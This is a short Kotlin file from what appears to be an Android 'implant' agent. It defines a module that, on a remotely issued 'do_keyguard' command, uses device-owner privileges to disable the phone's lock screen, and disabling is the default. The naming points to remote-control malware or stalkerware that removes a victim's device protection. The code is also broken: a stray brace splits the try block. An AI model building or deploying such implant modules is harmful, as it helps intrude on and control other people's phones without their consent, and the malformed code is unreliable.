package com.platform.agent.modules

import android.content.Context
import com.platform.agent.oem.DeviceOwnerHelper
import org.json.JSONObject

object DoKeyguardModule : ImplantModule {
    override val commandName = "do_keyguard"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val flag = params.optBoolean("disabled", true)
            val result = DeviceOwnerHelper.setKeyguardDisabled(context, flag)
    }
            if (result is JSONObject && !result.has("ok")) result.put("ok", true)
            result
        } catch (e: Exception) {
            JSONObject().put("ok", false).put("error", e.message ?: "do_keyguard_failed")
        }
    }
